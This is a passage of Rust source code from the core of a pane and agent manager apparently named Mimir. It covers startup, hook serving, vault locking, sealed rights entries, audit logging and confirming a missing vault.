        pane: PaneId,
        record: AgentRecord,
        at_ms: u64,
    ) {
        if let Some(core) = self.0.upgrade() {
            let _ = core
                .send(Envelope::Record {
                    site,
                    pane,
                    record: Box::new(record),
                    at_ms,
                })
                .await;
        }
    }

    /// Hands the core what the checking hook judged for a pane, for its
    /// record.
    pub(crate) async fn record_check(
        &self,
        site: RecordSite,
        pane: PaneId,
        call: Call,
        verdict: Verdict,
        at_ms: u64,
    ) {
        if let Some(core) = self.0.upgrade() {
            let _ = core
                .send(Envelope::RecordCheck {
                    site,
                    pane,
                    call: Box::new(call),
                    verdict,
                    at_ms,
                })
                .await;
        }
    }

    /// Hands the core an event of a hook on the host of this profile for a
    /// pane of that host.
    pub(crate) async fn deliver_remote(
        &self,
        profile: &str,
        pane: PaneId,
        mark: PaneMark,
        event: AgentEvent,
        at_ms: u64,
    ) {
        if let Some(core) = self.0.upgrade() {
            let _ = core
                .send(Envelope::RemoteHookEvent {
                    profile: profile.to_owned(),
                    pane,
                    mark,
                    event,
                    at_ms,
                })
                .await;
        }
    }
}

/// A handle to the running core. The core runs until `stop` is called or
/// the last handle is dropped.
#[derive(Clone)]
pub struct Core {
    envelopes: mpsc::Sender<Envelope>,
    /// The panes for which the queue of the core had no room for input
    /// (`crate::input_latch`), shared by every handle.
    held_input: Arc<Mutex<HashMap<PaneId, InputLatch>>>,
    /// The seals of what grants rights, kept in the vault of this core
    /// (`crate::seal`); none without a vault.
    seals: crate::seal::Seals,
    /// The place of the entries of this run, as it was found at the start
    /// (`crate::data_place`).
    place: crate::data_place::DataPlace,
}

impl Core {
    /// Starts the core on the current tokio runtime. The receiver gets all
    /// events; whoever holds it must keep reading.
    pub fn start(options: CoreOptions) -> (Self, mpsc::Receiver<Event>) {
        let host = LocalHost::new(
            options.shell.clone(),
            options.tmux.clone(),
            options.environment.clone(),
        );
        // With the home of the user the host can read below it: the
        // sessions of agents are kept there.
        let host = match &options.home {
            Some(home) => host.home(home.clone()),
            None => host,
        };
        let host = match &options.boxes {
            Some(boxes) => host.boxes(Arc::clone(boxes)),
            None => host,
        };
        Self::start_on(options, Arc::new(host))
    }

    /// Starts the core with the host its programs run on. Everything the
    /// core does on a machine, it asks of this host.
    pub fn start_on(
        mut options: CoreOptions,
        host: Arc<dyn Host>,
    ) -> (Self, mpsc::Receiver<Event>) {
        hooks_here::note_the_clock();
        let (envelopes, receiver) = mpsc::channel(REQUEST_QUEUE);
        let (events, events_receiver) = mpsc::channel(EVENT_QUEUE);
        // The hooks of the agents in the panes reach the core from here on.
        let hook_listener = options.hooks.take();
        let hook_socket = hook_listener
            .as_ref()
            .map(|listener| listener.path().to_owned());
        // Where it is written that the core pressed a key in a terminal
        // (`terminal_key`).
        let terminal =
            terminal_key::TerminalAnswers::with_log(hook_listener.as_ref().map(HookListener::log));
        let hook_watch = hook_socket
            .as_deref()
            .map(crate::hook_server::SocketWatch::of);
        // The hooks of SSH hosts reach the core by sockets beside it, and
        // are written into the same log. Their sockets on the hosts are
        // named after this device, so that two devices with the same
        // profile never take each other's: without the id of the device
        // nothing is forwarded.
        // The same store holds the user's own dangerous patterns, which the
        // checking hook judges with ("Hooks prüfen (PreToolUse)").
        // The place of the entries, found once: the one the program opened,
        // or the directory it named. One that does not open is not "none"
        // (`crate::data_place`, finding SF-1 of the audit of 25 December
        // 2026): the checker asks about every command, the remembered
        // sessions hide every session, and nothing below takes it for a
        // core without data.
        let place = options
            .place
            .take()
            .unwrap_or_else(|| crate::data_place::DataPlace::of_embedded(options.data.as_deref()));
        let store = match &place {
            crate::data_place::DataPlace::Open(store) => Some(Arc::clone(store)),
            // No entry is read or written; what that means is said by
            // whoever is handed `place` below.
            crate::data_place::DataPlace::NoPlace(_)
            | crate::data_place::DataPlace::Unusable(_) => None,
        };
        let device = store
            .as_ref()
            .and_then(|store| remote_hooks::device_digits(store.device()));
        let hook_serving = hook_listener.as_ref().and_then(|listener| {
            Some(HookServing {
                link: CoreLink(envelopes.downgrade()),
                log: listener.log(),
                directory: remote_hooks::sockets_of_hosts(listener.path())?,
                device: device?,
                place: place.clone(),
                modes: Arc::default(),
            })
        });
        // What the core itself records has a log of its own, which needs no
        // socket; the events of the hooks are written by what serves them.
        let events_log = hook_listener.as_ref().map(HookListener::log);
        let core_log = options.security_log.or_beside(events_log.clone());
        // What the other logs are owed and cannot write is counted there.
        if let Some(events_log) = &events_log {
            core_log.counts_for(events_log);
        }
        let hook_task = hook_listener.map(|listener| {
            let link = CoreLink(envelopes.downgrade());
            let checker = crate::hook_server::Checker::of(&place);
            tokio::spawn(crate::hook_server::serve(listener, link, checker))
        });
        // One guard for the whole run, made here and nowhere else: it
        // counts the wrong PINs of the run, and a second guard for the
        // same key would start that count anew.
        let key = options.hardware_key.take().map(|key| {
            let mut guard = Guard::new(key);
            // The window is told each time a PIN goes to the key, so
            // that it can say "touch the key now" at the moment the
            // key blinks, also the second time of a request that asks
            // it twice. The guard works on a thread of its own and
            // waits for nobody: the word is passed on from beside it.
            let (events, runtime) = (events.clone(), tokio::runtime::Handle::current());
            guard.tell_before_sending(Box::new(move || {
                let events = events.clone();
                runtime.spawn(async move {
                    let _ = events.send(Event::KeyWaits {}).await;
                });
            }));
            Arc::new(Mutex::new(guard))
        });
        // Above every number an earlier run on this device gave.
        let numbers = PaneNumbers::of(&place);
        let vault = options
            .vault
            .as_deref()
            .map(|directory| Arc::new(Vault::open(directory)));
        // Whether a vault was seen in this run: one latch for the record
        // and the seals, so that a vault that vanishes (or was hidden
        // before this start, with the record's key left beside it) is
        // taken as locked by both, never as absent (`crate::vault_seen`).
        let vault_seen = crate::vault_seen::VaultSeen::new();
        // The second witness that a vault existed (finding H5,
        // `crate::vault_marker`): a marker in the data directory and one
        // beside the record. A vault that is set up gets them now (one made
        // before them too); where none is set up, a marker says that one
        // was, and the vault counts as missing, never as absent, until the
        // user says in the window that it is gone.
        let vault_markers = crate::vault_marker::VaultMarkers::new(
            options.data.iter().chain(options.record.iter()).cloned(),
        );
        if let Some(vault) = &vault {
            if vault.state() == VaultState::NotSetUp {
                if vault_markers.any() {
                    vault_seen.saw();
                }
            } else {
                vault_seen.saw();
                let _ = vault_markers.write();
            }
        }
        // The record of what the agents did, in its own place; tidied once
        // at the start, away from the core. Sealed with the vault whenever
        // one is set up or was seen, plain without one (`docs/SPEC.md`,
        // "Verschlüsselt mit dem Vault"). Its level for this machine is an
        // entry of the store, "what was done" where there is none.
        let record_store = options
            .record
            .as_deref()
            .and_then(|directory| {
                let vault = vault
                    .clone()
                    .map(|vault| vault as Arc<dyn record::RecordVault>);
                RecordStore::with_vault_seen(
                    directory,
                    record::RecordLimits::default(),
                    vault,
                    vault_seen.clone(),
                )
                .ok()
            })
            // What a size pushes out of the record is written into the log
            // of hooks before it goes; without a log nothing is pushed out.
            .map(|store| store.with_drop_log(record::AuditDrops::into_log(events_log)))
            // What the limits did in earlier runs is kept beside the record.
            .map(record::RecordStore::with_kept_notes)
            // That entries wait for the vault stands on the disk as a number,
            // and what an earlier run left there is said below.
            .map(record::RecordStore::with_waiting_note)
            .map(Arc::new);
        if let Some(record_store) = &record_store {
            let (record_store, log) = (Arc::clone(record_store), core_log.clone());
            tokio::task::spawn_blocking(move || {
                let now = crate::hook_server::now_ms();
                if let Some(never_kept) = record_store.never_kept() {
                    // Written, or counted as missing: said either way.
                    log.never_kept(now, never_kept.count());
                    record_store.never_kept_is_logged();
                }
                record_store.tidy(now);
            });
        }
        // Every wrong master password, by whatever way it was typed, is an
        // entry of the log (`docs/SPEC.md`, "Selbstsperre des Tresors").
        // Written on the thread that tried it, never the core's.
        if let Some(vault) = &vault {
            let log = core_log.clone();
            vault.when_master_is_wrong(Box::new(move || {
                log.after(crate::vault_lock::vault_entry("vault_master_wrong"));
            }));
            // Every taking in of deletions made while the vault was
            // locked: their files are gone then, and somebody who can
            // write the files could have left the notes (finding L1 of the
            // second review of the vault).
            let log = core_log.clone();
            vault.when_deletions_are_taken_in(Box::new(move || {
                log.after(crate::vault_lock::vault_entry(DELETIONS_TAKEN_IN));
            }));
            // A file of the count of wrong master passwords that is no
            // count closes the way of the master password for a while:
            // never without a trace (finding L4 of the third review).
            let log = core_log.clone();
            vault.when_attempts_are_damaged(Box::new(move || {
                log.after(crate::vault_lock::vault_entry(ATTEMPTS_DAMAGED));
            }));
        }
        // Every lock of the vault, whoever locks it, is told to the window.
        let lock_teller = vault
            .as_deref()
            .map(|vault| LockTeller::listen(vault, events.clone(), core_log.clone()));
        let suspend_watched = crate::vault_lock::boot_time().is_some();
        // What logind says of a screen lock and a suspend, heard by a task
        // of its own; the core decides what follows. A core started without
        // a bus does not listen at all, by how it was started (a run a test
        // drives), and says so in those words.
        let screen_lock_asked = options.screen_lock_bus.is_some();
        let screen_lock = options
            .screen_lock_bus
            .clone()
            .map(|bus| crate::screen_lock::start(LockSource::Logind, bus));
        // The same from the screen saver of the desktop, on the session bus.
        let screen_saver = options
            .screen_saver_bus
            .clone()
            .map(|bus| crate::screen_lock::start(LockSource::ScreenSaver, bus));
        // The keyring is told where the panes are before anything asks it:
        // what runs in one of them is no keyring (finding KR-M1).
        let keyring = options.keyring.take().map(|backend| {
            backend.guard_with(Arc::new(crate::keyring_guard::CoreGuard::new(
                Arc::clone(&host),
                core_log.log(),
            )));
            Arc::new(Keyring::new(backend))
        });
        let sources = Sources::new(vault.clone(), keyring);
        // The seals of what grants rights live in this vault. The checking
        // hook of agents reads the user's patterns with them, where no gate
        // is.
        let seals = vault
            .clone()
            .map_or_else(crate::seal::Seals::none, |vault| {
                // With the places of the markers: there the witness that
                // seals were made is kept (review of 25 December 2026, VH-M3).
                crate::seal::Seals::of_vault_witnessed(
                    vault,
                    vault_seen.clone(),
                    vault_markers.places().to_vec(),
                )
            });
        if let Some(store) = &store {
            seals.load_held(store, vault_markers.ended());
            // Once, where there never was a vault: what exists is taken
            // over, and the page "AI" lists it (finding C6 of the review of
            // 24 December 2026).
            if let Some(marker) = options.rights_taken_over.as_deref() {
                // Said in the log, so that a take-over nobody expected can
                // be noticed (finding D10).
                if seals.take_over_once(store, marker) > 0 {
                    core_log.after(crate::vault_lock::vault_entry(RIGHTS_TAKEN_OVER));
                }
            }
        }
        if vault.is_some() {
            crate::seal::use_for_process(seals.clone());
        }
        // The level of the record for this machine, as the user chose it:
        // an entry nobody sealed decides nothing, and while the seals
        // cannot be read the default holds (`crate::record_level`; read
        // again at every opening of the vault).
        let record_local = Arc::new(crate::record_level::Local::of(&place, &seals));
        // After how long without use the vault locks itself: the user's
        // setting, 30 minutes where there is none (decision D2), and no
        // longer than that while its seal cannot be read (finding M7; read
        // again at every opening of the vault).
        let auto_lock = match &place {
            crate::data_place::DataPlace::Open(store) => {
                crate::vault_lock::setting_in(store, &seals)
            }
            crate::data_place::DataPlace::NoPlace(_) => {
                crate::vault_lock::AutoLockSetting::default()
            }
            // The user's choice cannot be read, and it may have been the
            // shortest: that one holds until the directory opens again.
            crate::data_place::DataPlace::Unusable(_) => {
                crate::vault_lock::AutoLockSetting::place_unusable()
            }
        };
        // Mimir as the password helper of `ssh`, with the secrets of this
        // vault; the window hears when a login waits for it to be opened.
        // Never where this process's memory is not protected, also not
        // after the user chose to open the vault anyway (`docs/SPEC.md`,
        // "Tresor ohne Schutz des Speichers"): the helper's listener is
        // dropped, and `ssh` asks in the pane as for any other profile.
        let memory = options.memory;
        let shut_by_start = options.vault_shut_by_start.take();
        let askpass = options.askpass.take().filter(|_| memory.is_whole());
        let mut runtimes = runtimes::Runtimes::default();
        // Said here and once: that a box cannot be made for want of the program
        // that makes it never makes a pane plain (finding N8).
        runtimes.set(match &options.boxes {
            Some(_) => options.pane_runtime,
            None => PaneRuntime::Plain,
        });
        let askpass = askpass.map(|listener| {
            Arc::new(crate::askpass::start(
                listener,
                vault.clone(),
                events.clone(),
            ))
        });
        if let Some(askpass) = &askpass {
            core_log.counts_for(&askpass.log());
        }
        // The directory of the short-lived files of logins with a key of
        // Mimir's: what a run that ended badly left there (a handle, an
        // agent's socket) goes now, before any login; what another Mimir
        // that runs has there stays.
        let ssh_key_runtime = options
            .ssh_keys
            .as_deref()
            .and_then(|path| RuntimeDir::for_run(path).ok());
        // Which pane ran isolated, in the store the core has opened: none
        // is opened for these entries.
        let isolated_panes =
            crate::isolated_panes::IsolatedPanes::of(crate::isolated_panes::Place::of_run(&place))
                .beside(seals.clone());
        let isolation = crate::isolation_read::RunRecords::new(isolated_panes.clone());
        let state = State {
            key,
            key_grant: Arc::default(),
            back: envelopes.downgrade(),
            ssh_hosts: HashMap::new(),
            profile_vouches: HashMap::new(),
            way_questions: HashMap::new(),
            confirmed_ways: HashMap::new(),
            last_ways: crate::last_ways::LastWays::new(options.last_ways.clone()),
            retired: RetiredHosts::new(),
            pane_hosts: HashMap::new(),
            profiles: Profiles::of(&place).sealed_by(seals.clone()),
            host_sessions: HostSessions::of(place.clone()),
            isolated_panes,
            ssh_directory: options.ssh_directory.clone(),
            go_profiles: options.go_profiles.clone(),
            typed_into: typed_into::TypedInto::default(),
            talks: talk_to::Talks::default(),
            isolation: Arc::new(isolation),
            vault,
            lock_teller,
            vault_seen,
            vault_markers,
            begins_isolated: false,
            begins_unproven: false,
            begins_closed: None,
            enters_new: false,
            made_here: Vec::new(),
            pane_made: HashMap::new(),
            said_unproven: false,
            told_away: Arc::default(),
            sources,
            askpass,
            ssh_key_runtime,
            options,
            host,
            events,
            panes: HashMap::new(),
            remote_sessions: HashMap::new(),
            pane_marks: HashMap::new(),
            local_marks: HashMap::new(),
            runtimes,
            adopted_marks: HashMap::new(),
            hook_states: HashMap::new(),
            held_seals: seals.clone(),
            held: held_calls::HeldCalls::default(),
            terminal,
            check_counts: HashMap::new(),
            hook_socket,
            hook_watch,
            hook_serving,
            host_plans: HashMap::new(),
            hook_task,
            processes: HashMap::new(),
            sessions: HashMap::new(),
            agent_states: HashMap::new(),
            last_agents: HashMap::new(),
            agent_askers: None,
            agent_more: agent_state::AgentMore::default(),
            agents_unwanted: HashSet::new(),
            numbers,
            record_store,
            record_local,
            record_rate: RecordRate::default(),
            record_too_many: TooMany::default(),
            record_line: crate::in_order::InOrder::default(),
            record_dropped: 0,
            data_store: store,
            data_place: place.clone(),
            core_log,
            ends_kept: None,
            auto_lock: Arc::new(Mutex::new(auto_lock)),
            suspend_watched,
            screen_locks: Arc::default(),
            screen_lock_asked,
            memory: MemoryGuard::new(memory, shut_by_start),
            starter: start::Starter::new(envelopes.downgrade()),
        };
        // Entries of the panes that ran isolated that do not read isolate
        // what they could concern: the window hears it with its first
        // events, not when a pane happens to enter a session.
        state.say_unread_entries();
        // What locks the vault by itself does not live on the task it
        // watches (finding R2 of the audit of robustness): a thread of its
        // own, which the core's loop only tells that it still turns.
        let beat = crate::vault_watch::start(crate::vault_watch::Watched {
            vault: state.vault.clone(),
            teller: state.lock_teller.clone(),
            auto_lock: Arc::clone(&state.auto_lock),
            screen_lock,
            screen_saver,
            screen_locks: Arc::clone(&state.screen_locks),
            events: state.events.clone(),
            pace: state.options.core_watch,
        });
        tokio::spawn(run(state, receiver, beat));
        let core = Self {
            envelopes,
            held_input: Arc::default(),
            seals,
            place,
        };
        (core, events_receiver)
    }

    /// The place of the entries of this run as the core found it at its
    /// start: for whoever shares it, and for the word to the user where it
    /// cannot be used (`crate::data_place`).
    pub fn data_place(&self) -> crate::data_place::DataPlace {
        self.place.clone()
    }

    /// The seals of what grants rights, in the vault of this core: for the
    /// gate of the control interface and the window, which check and make
    /// them with the same vault (`crate::seal`). None without a vault.
    pub fn seals(&self) -> crate::seal::Seals {
        self.seals.clone()
    }

    /// Queues a request now and returns the future of its response, for
    /// clients that cannot wait, like a user interface. Requests sent this
    /// way reach the core in the order of the calls, whether or not anyone
    /// awaits the responses. If too many requests are waiting already, the
    /// response is an error.
    pub fn send(&self, request: Request) -> impl Future<Output = Response> + Send + 'static {
        self.send_from(InputSource::User, request)
    }

    /// The same for a request that carries out what a client of the control
    /// interface asked for. What of it is input for a pane is held apart
    /// from the user's, and waits for the user where the beginning of a
    /// line of theirs is left in the pane (`crate::input_latch`).
    pub fn send_for_client(
        &self,
        request: Request,
    ) -> impl Future<Output = Response> + Send + 'static {
        self.send_from(InputSource::Client, request)
    }

    /// The same for input of a client that the user has just said yes to
    /// (`Stamp::agreed`): it is held like a client's, and where it holds an
    /// Enter that one has the user's word.
    pub fn send_on_a_yes(
        &self,
        request: Request,
    ) -> impl Future<Output = Response> + Send + 'static {
        self.send_stamped(Stamp::agreed(), request)
    }

    fn send_from(
        &self,
        source: InputSource,
        request: Request,
    ) -> impl Future<Output = Response> + Send + 'static {
        self.send_stamped(Stamp::now(source_of(source, &request)), request)
    }

    fn send_stamped(
        &self,
        stamp: Stamp,
        request: Request,
    ) -> impl Future<Output = Response> + Send + 'static {
        let queued = self.queue(request, stamp);
        async move {
            match queued {
                Ok(response) => response.await.unwrap_or_else(|_| stopped()),
                Err(refused) => refused,
            }
        }
    }

    /// Puts a request into the queue of the core, or says why not. Input
    /// for a pane that follows input there was no room for is refused with
    /// it, also when there is room again (`crate::input_latch`).
    fn queue(
        &self,
        request: Request,
        stamp: Stamp,
    ) -> Result<oneshot::Receiver<Response>, Response> {
        let input_for = match &request {
            Request::Input { pane, .. }
            | Request::Paste { pane, .. }
            | Request::PasteAsText { pane, .. } => Some(*pane),
            _ => None,
        };
        let mut held = self
            .held_input
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        if let Some(pane) = input_for {
            let drained = self.envelopes.capacity() == self.envelopes.max_capacity();
            if let Some(latch) = held.get_mut(&pane) {
                if !latch.lets_in(drained, stamp) {
                    return Err(pane::input_held());
                }
                if latch.is_open() {
                    held.remove(&pane);
                }
            }
        }
        let (reply, response) = oneshot::channel();
        match self
            .envelopes
            .try_send(Envelope::Request(request, stamp, reply))
        {
            Ok(()) => Ok(response),
            Err(mpsc::error::TrySendError::Full(_)) => {
                if let Some(pane) = input_for {
                    held.entry(pane).or_default().refused(stamp);
                }
                Err(error(
                    ErrorCode::Busy,
                    "the core has too many requests waiting",
                ))
            }
            Err(mpsc::error::TrySendError::Closed(_)) => Err(stopped()),
        }
    }

    /// Sends a request and waits for its response. Waits, too, while many
    /// requests are queued already.
    pub async fn request(&self, request: Request) -> Response {
        let stamp = Stamp::now(source_of(InputSource::User, &request));
        let (reply, response) = oneshot::channel();
        if self
            .envelopes
            .send(Envelope::Request(request, stamp, reply))
            .await
            .is_err()
        {
            return stopped();
        }
        response.await.unwrap_or_else(|_| stopped())
    }

    /// [`Request::TalkTo`] for the gate, with what lets it go in: once
    /// `permit` ends, nothing more of this call is written, however far it
    /// is (`crate::talk_permit`).
    pub async fn talk_to(
        &self,
        pane: PaneId,
        text: Option<String>,
        enter: bool,
        permit: TalkPermit,
    ) -> Response {
        let wanted = talk_to::Wanted {
            pane,
            text,
            enter,
            permit,
        };
        let (reply, response) = oneshot::channel();
        if self
            .envelopes
            .send(Envelope::Talk(wanted, reply))
            .await
            .is_err()
        {
            return stopped();
        }
        response.await.unwrap_or_else(|_| stopped())
    }

    /// Ends all programs and returns when they are gone.
    pub async fn stop(self) {
        let (done, finished) = oneshot::channel();
        if self.envelopes.send(Envelope::Stop(done)).await.is_ok() {
            let _ = finished.await;
        }
    }
}

/// How the record of the agents stands: its place, the level of this
/// machine, its size (read away from the core) and its limits.
async fn record_status(
    store: Option<Arc<RecordStore>>,
    local: crate::record_level::Standing,
    dropped: u64,
) -> RecordStatus {
    let limits = store
        .as_ref()
        .map_or_else(record::RecordLimits::default, |store| store.limits());
    let place = store
        .as_ref()
        .map(|store| store.directory().to_string_lossy().into_owned());
    let (bytes, seal, limited, earlier, notes_file, never_kept) = match store {
        Some(store) => tokio::task::spawn_blocking(move || {
            (
                store.bytes(),
                store.seal_state(),
                store.limited(),
                store.earlier(),
                store.notes_file(),
                store.never_kept(),
            )
        })
        .await
        .unwrap_or_default(),
        None => Default::default(),
    };
    RecordStatus {
        place,
        local: local.level,
        local_stored: local.stored,
        bytes,
        max_bytes: limits.store_bytes,
        max_pane_bytes: record::budget::pane_bytes(limits.file_bytes),
        max_age_days: u32::try_from(limits.age_ms / (24 * 60 * 60 * 1000)).unwrap_or(u32::MAX),
        encrypted: seal.vault,
        dropped,
        sealing: seal.sealing,
        key_check: seal.check.map(|check| match check {
            record::KeyCheck::Fine => mimir_proto::RecordKeyCheck::Fine,
            record::KeyCheck::Made => mimir_proto::RecordKeyCheck::Made,
            // A new key pair after a new key of the vault: for the page a
            // key that was made, with nothing lost.
            record::KeyCheck::Renewed => mimir_proto::RecordKeyCheck::Made,
            record::KeyCheck::Swapped => mimir_proto::RecordKeyCheck::Swapped,
            record::KeyCheck::Orphaned => mimir_proto::RecordKeyCheck::Orphaned,
        }),
        waiting: seal.waiting,
        lost: seal.lost,
        plain_files: seal.plain_files,
        plain_bytes: seal.plain_bytes,
        plain_oldest_ms: seal.plain_oldest,
        plain_newest_ms: seal.plain_newest,
        pane_hour_bytes: record::budget::hour_bytes(limits.file_bytes),
        limited: limited
            .into_iter()
            .map(|limited| mimir_proto::RecordLimited {
                pane: limited.pane.map(PaneId),
                over_budget: limited.note.over_budget,
                over_budget_at_ms: limited.note.over_budget_at,
                pushed_out: limited.note.pushed_out,
                pushed_out_at_ms: limited.note.pushed_out_at,
                unwritten: limited.note.unwritten,
                unwritten_at_ms: limited.note.unwritten_at,
            })
            .collect(),
        earlier: (earlier != record::PaneNote::default()).then_some(mimir_proto::RecordLimited {
            pane: None,
            over_budget: earlier.over_budget,
            over_budget_at_ms: earlier.over_budget_at,
            pushed_out: earlier.pushed_out,
            pushed_out_at_ms: earlier.pushed_out_at,
            unwritten: earlier.unwritten,
            unwritten_at_ms: earlier.unwritten_at,
        }),
        limits_file: notes_file.map(|file| file.to_string_lossy().into_owned()),
        never_kept: never_kept.map(|never_kept| mimir_proto::RecordNeverKept {
            entries: never_kept.entries,
            since_ms: never_kept.since,
            unread: never_kept.unread,
        }),
    }
}

/// The code of a failure of the record: a vault that is not open is told
/// as such.
fn record_code(failure: &record::RecordError) -> ErrorCode {
    if record::needs_the_vault(failure) {
        ErrorCode::Locked
    } else {
        ErrorCode::Unavailable
    }
}

/// After the vault was opened (or set up): the record checks its key
/// against the vault's (or makes one) and seals what waited in memory.
/// Nothing of this keeps the vault from being open; what the check found
/// is for the page to show, and a swapped or orphaned key is written into
/// the core's own log once, when it is found.
fn record_after_opening(
    store: Option<&RecordStore>,
    vault: Option<&Vault>,
    log: Option<&AuditLog>,
) {
    let (Some(store), Some(vault)) = (store, vault) else {
        return;
    };
    if vault.state() == VaultState::Unlocked {
        let _ = store.unlocked();
        // A move of "make the key of the record anew" that broke off.
        store.finish_aside(crate::hook_server::now_ms());
    }
    let Some(log) = log else {
        return;
    };
    let finding = store.take_key_finding();
    let word = match finding {
        Some(record::KeyCheck::Swapped) => record::KEY_SWAPPED_WORD,
        Some(record::KeyCheck::Orphaned) => record::KEY_ORPHANED_WORD,
        _ => return,
    };
    // Said at the next opening where the log takes nothing now.
    if let (Err(_), Some(finding)) = (log.record(&crate::vault_lock::vault_entry(word)), finding) {
        store.give_back_finding(finding);
    }
}

/// Runs an act that gives the vault a new key (a way removed, another master
/// password, the take-over). What it makes final and in which state the ways
/// were is written into the log (`crate::vault_ways_log`); and since a new
/// key of the vault retires the key of the record, the new one is made right
/// after it (finding V-M3 of the audit of the vault).
fn with_new_key(
    vault: Option<&Vault>,
    record: Option<&RecordStore>,
    log: &SecurityLog,
    act: impl FnOnce() -> Response,
) -> Response {
    let kind = crate::vault_ways_log::Act::NewKey;
    let answer = crate::vault_ways_log::around(vault, log, kind, act);
    record_after_opening(record, vault, log.log().as_deref());
    answer
}

/// After the vault was opened: the seals over rights entries are looked
/// at (nothing is made), and if their key or index does not read, or is
/// gone although the vault lists it (`crate::seal::SealState::Unreadable`),
/// that is written into the core's own log (`vault_seals_unreadable`,
/// nothing beside it), so that a deletion from outside is never silent.
/// The page "AI" says the same.
fn seals_after_opening(seals: &crate::seal::Seals, log: Option<&AuditLog>) {
    if !seals.unreadable_now() {
        return;
    }
    if let Some(log) = log {
        let word = crate::vault_lock::vault_entry(SEALS_UNREADABLE);
        seals.unreadable_said(log.record(&word).is_ok());
    }
}

/// The same for seals or a register that became unreadable while the vault is
/// open: once until they read again, where no opening said it.
fn seals_each_minute(seals: &crate::seal::Seals, log: Option<&AuditLog>) {
    if !seals.unreadable_now() {
        // A vault that is locked says nothing about it.
        if matches!(seals.state(), crate::seal::SealState::Open { .. }) {
            seals.unreadable_said(false);
        }
    } else if !seals.is_unreadable_said() {
        seals_after_opening(seals, log);
    }
}

/// What the user restricted beside the vault is not what Mimir wrote
/// ([`crate::seal::LIMITS_LOST`]): said in the core's own log when it is found,
/// so that a deletion from outside is never silent. The page "AI" says what
/// holds then.
fn limits_lost(seals: &crate::seal::Seals, log: Option<&AuditLog>) {
    let Some(log) = log.filter(|_| seals.take_limits_lost()) else {
        return;
    };
    let word = crate::vault_lock::vault_entry(crate::seal::LIMITS_LOST);
    if log.record(&word).is_err() {
        seals.give_back_limits_lost();
    }
}

/// Whether the logs still have the end the vault keeps of them, said in the
/// core's own log if not; what they end with now is kept
/// ([`crate::log_ends::look`]). At every opening, once a minute and at the
/// end.
fn keep_ends(vault: Option<&Arc<Vault>>, record: Option<&RecordStore>, log: Option<&AuditLog>) {
    if let Some(vault) = vault {
        let vault = crate::seal::VaultSeals::new(Arc::clone(vault));
        crate::log_ends::look(&vault, record, log);
    }
}

/// After the vault was opened (or set up): the setting of the time
/// without use is read again with its seal, which can be read now (finding
/// M7 of the third review). Until the first opening an entry longer than
/// the default holds only as the default; what the store says now is what
/// holds from here on, as far as its seal vouches for it.
fn auto_lock_after_opening(
    store: Option<&crate::store::Store>,
    seals: &crate::seal::Seals,
    auto_lock: &Mutex<crate::vault_lock::AutoLockSetting>,
) {
    let Some(store) = store else {
        return;
    };
    let setting = crate::vault_lock::setting_in(store, seals);
    *auto_lock
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner()) = setting;
}

/// The word of the entry [`seals_after_opening`] writes; one of
/// `crate::audit::VAULT_ACTIONS`.
const SEALS_UNREADABLE: &str = "vault_seals_unreadable";

/// The word of the entry [`confirm_vault_gone`] writes; one of
/// `crate::audit::VAULT_ACTIONS`.
const VAULT_GONE: &str = "vault_gone_confirmed";

/// What the core answers to a set-up over a missing vault.
const MISSING_NOT_SET_UP: &str =
    "a vault existed here and is not found: put it back, or say on the page Vault that it is gone";

/// Whether the vault is missing: none is set up now, and one was seen in
/// this run, by being set up, by what it left beside the record, or by a
/// marker at the start (`crate::vault_marker`, finding H5). Then "no vault"
/// is not believed until the user says that it is gone.
fn vault_missing(vault: Option<&Vault>, seen: &crate::vault_seen::VaultSeen) -> bool {
    vault.is_some_and(|vault| vault.state() == VaultState::NotSetUp && seen.seen())
}

/// After the vault was set up or opened: the markers that witness it are
/// written (kept as they are where they say so already), so that a vault
/// made before them gets them too. Nothing of this keeps the vault from
/// being open.
fn markers_after_opening(markers: &crate::vault_marker::VaultMarkers, vault: Option<&Vault>) {
    if vault.is_some_and(|vault| vault.state() != VaultState::NotSetUp) {
        let _ = markers.write();
    }
}

/// The user said in the window that the missing vault is gone (finding
/// H5): only while it is missing. What was restricted is written beside the
/// vault first, then the markers go; if one of the two does not work, the vault
/// stays missing and the core says so. Then the vault ends as when the user
/// deletes it in the window, but every rights entry of now waits for the user's
/// confirmation (`Seals::hold`); the record is plain again and what was sealed
/// with the vault goes (no key opens it now). Written into the core's own log (`vault_gone_confirmed`,
/// nothing beside it). No tool of the control interface asks for this.
fn confirm_vault_gone(
    vault: Option<&Vault>,
    seen: &crate::vault_seen::VaultSeen,
    markers: &crate::vault_marker::VaultMarkers,
    seals: &crate::seal::Seals,
    record: Option<&RecordStore>,
    log: Option<&AuditLog>,
    store: Option<&Arc<crate::store::Store>>,
) -> Response {
    if !vault_missing(vault, seen) {
        return error(ErrorCode::Invalid, "no vault is missing");
    }
    // In the log first, or it does not happen.
    let logged = log.is_some_and(|log| {
        log.record(&crate::vault_lock::vault_entry(VAULT_GONE))
            .is_ok()
    });
    if !logged {
        return error(
            ErrorCode::Unavailable,
            "the log could not be written, so nothing was changed",
        );
    }
    // What stands in the store now counted for nothing without its vault,
    // and may have been planted for this moment: it waits for the user's
    // confirmation on the page "AI" (finding N6 of the fourth review).
    // From the next start on none of them counts before the user's word in
    // that run, noted in the store and beside the markers (finding P9 of
    // the fifth review).
    let held = markers.leave_ended().is_ok()
        && store.is_none_or(|store| {
            let before = seals.before_end(store);
            seals.note_end(store) && before.is_some_and(|before| seals.end_with(store, before))
        });
    if !held {
        seals.end_not_done();
        return error(
            ErrorCode::Unavailable,
            "the stored entries could not be put aside for your confirmation, so nothing was \
             changed",
        );
    }
    // In this order, as in `Request::DeleteVault`: a run that breaks off in
    // between leaves a marker, so that the next start finds a missing vault
    // and holds everything back (finding L2 of the review of `9e941716`). From
    // here on nothing is taken back: asked again, it goes on.
    if !seals.limits_leave() {
        return error(
            ErrorCode::Unavailable,
            "what you restricted could not be written beside the vault, so the vault still counts \
             as missing: do it again",
        );
    }
    if let Err(failure) = markers.remove() {
        return error(
            ErrorCode::Unavailable,
            format!(
                "the marker of the vault cannot be removed: {}",
                failure.kind()
            ),
        );
    }
    seals.vault_is_over();
    // The record lowers the same latch; without a record it is lowered
    // here.
    seen.ended();
    if let Some(record) = record {
        let _ = record.vault_ended();
    }
    Response::Done
}

/// The word of the entry written when the vault takes in deletions made
/// while it was locked ([`Vault::when_deletions_are_taken_in`]); one of
/// `crate::audit::VAULT_ACTIONS`.
